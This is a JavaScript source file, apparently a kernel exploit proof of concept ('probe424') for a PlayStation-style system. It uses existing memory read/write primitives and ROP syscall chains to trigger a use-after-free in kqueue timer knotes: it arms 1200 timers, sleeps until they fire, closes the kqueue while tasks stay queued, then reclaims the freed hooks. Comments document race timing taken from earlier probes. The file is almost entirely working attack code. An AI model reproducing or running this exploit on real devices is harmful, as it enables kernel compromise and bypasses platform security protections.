// probe424 — trigger by construction: arm, WAIT for the fires, then close.
//
// probe423 result (2026-12-04): aligned burst, a=2326.85 ns, poll at
// 20/300/1500 ms = 0/0/0, no crash. Why: with d_i = BASE + (K-1-i)*a the
// common fire instant is
//     T = arm_end + BASE + e0 - a
// i.e. ~100 us AFTER the arm syscall returns. close() is the next ROP entry,
// so if it wins that ~100 us race every callout is still pending and
// callout_stop() cancels it -> no task ever queued. probe372 won that race;
// this boot lost it. Alignment is a coin flip, not a trigger.
//
// This probe removes the race: arm K timers at the 100 us clamp floor, then
// nanosleep(1 ms) so every callout has definitely fired and enqueued its task,
// THEN close() frees the hooks while ~1190 tasks are still queued (the single
// SceFastTaskq worker drains only a few per ms). armD then reclaims the freed
// hooks; the stale tasks activate the kqD knotes as they drain.
//
// Round 1 is a control: 8 timers on a separate kqueue, 100 ms sleep, non-blocking
// poll. The long wait lets those 8 tasks drain before the poll deletes their
// knotes (a 1 ms poll could free the hooks with tasks still queued — an
// uncontrolled mini-UAF). n=8 proves the -15 timer fires, nanosleep works, and
// the non-blocking poll is correct. n=0 means this boot's filter is not firing.
//
// Rounds: 0 create | 1 timer control | 2 arm+wait+close+armD
//         3 poll @500 ms | 4 poll @2000 ms
const SYS = { kqueue: 362, kevent: 363, close: 6, nanosleep: 240 };
const K = 1200, M = 64, CT = 8;
const PAST_NS = 100000;          // 100 us clamp floor
let ch = 0, chOri = 0, evbuf = 0, tsBurst = 0, tsLong = 0, tsZero = 0;
let sleep1 = 0, sleep100 = 0, sleep500 = 0, sleep2s = 0;
let kqT = -1, kqA = -1, kqD = -1;
let armT = -2, waitT = -2, pollT = -2;
let armA = -2, waitA = -2, clsA = -2, armD = -2, nev1 = -2, nev2 = -2;
let ident = -1, flags = 0, dat = 0;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;   // 128-bit fixed point: 2^64 == 1 s
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1); // filter -15, EV_ADD|EV_ONESHOT
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  chOri = malloc(M * 0x20);
  evbuf = malloc(M * 0x20);
  tsBurst = malloc(16); tsLong = malloc(16); tsZero = malloc(16);
  sleep1 = malloc(16); sleep100 = malloc(16); sleep500 = malloc(16); sleep2s = malloc(16);
  setTs(tsBurst, 0, frac64(PAST_NS));
  setTs(tsLong, 99, 0n);
  write64(sleep1, 0n); write64(sleep1 + 8, 1000000n);        // 1 ms
  write64(sleep100, 0n); write64(sleep100 + 8, 100000000n);  // 100 ms
  write64(sleep500, 0n); write64(sleep500 + 8, 500000000n);  // 500 ms
  write64(sleep2s, 2n); write64(sleep2s + 8, 0n);            // 2 s
  write64(tsZero, 0n); write64(tsZero + 8, 0n);
  globalThis.POC_ROUNDS = 5;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueueT' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueueA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueueD' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    // Control: the -15 timer must fire and activate knotes.
    fillkev(ch, CT, 0x2000, tsBurst);
    return [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqT, ch, CT, 0, 0, 0], tag: 'armT' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep100, 0], tag: 'waitT' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqT, 0, 0, evbuf, CT, tsZero], tag: 'pollT' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    fillkev(ch, K, 0x1000, tsBurst);
    fillkev(chOri, M, 0x7000, tsLong);
    return [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'armA' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep1, 0], tag: 'waitA' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'closeA' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, chOri, M, 0, 0, 0], tag: 'armD' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) return [
    { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep500, 0], tag: 'wait500' },
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, tsZero], tag: 'poll500' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  return [
    { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep2s, 0], tag: 'wait2s' },
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, tsZero], tag: 'poll2s' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { kqT = num(v[1]); kqA = num(v[2]); kqD = num(v[3]); return false; }
  if (R === 1) {
    armT = num(v[1]); waitT = num(v[2]); pollT = num(v[3]);
    beacon('P424CTL', `arm=${armT}|wait=${waitT}|poll=${pollT}|kqT=${kqT}`);
    return false;
  }
  if (R === 2) {
    armA = num(v[1]); waitA = num(v[2]); clsA = num(v[3]); armD = num(v[4]);
    beacon('P424B', `armA=${armA}|wait=${waitA}|close=${clsA}|armD=${armD}|K=${K}`);
    return false;
  }
  const nv = num(v[2]);
  if (R === 3) nev1 = nv; else nev2 = nv;
  if (nv > 0) {
    const parts = [];
    const lim = Math.min(nv, 8);
    for (let k = 0; k < lim; k++) {
      try {
        const b = evbuf + k * 0x20;
        const id = read_uint32(read_memory(b, 4, 'c'), 0);
        const fl = read_uint32(read_memory(b + 8, 4, 'c'), 0);
        const da = read_uint32(read_memory(b + 0x10, 4, 'c'), 0);
        parts.push(`0x${id.toString(16)}/${fl.toString(16)}/${da}`);
      } catch (x) { parts.push('?'); }
    }
    beacon(`P424EV${R}`, `n=${nv}|` + parts.join(','));
    try {
      ident = read_uint32(read_memory(evbuf, 4, 'c'), 0);
      flags = read_uint32(read_memory(evbuf + 8, 4, 'c'), 0);
      dat = read_uint32(read_memory(evbuf + 0x10, 4, 'c'), 0);
    } catch (x) {}
  }
  beacon(`P424POLL${R}`, `n=${nv}`);
  return false;
}
function poc_finish() {
  beacon('P424', `kq=${kqT},${kqA},${kqD}|ctl=${armT},${waitT},${pollT}|main=${armA},${waitA},${clsA},${armD}|poll=${nev1}/${nev2}|ev=${ident}/${flags}/${dat}`);
}
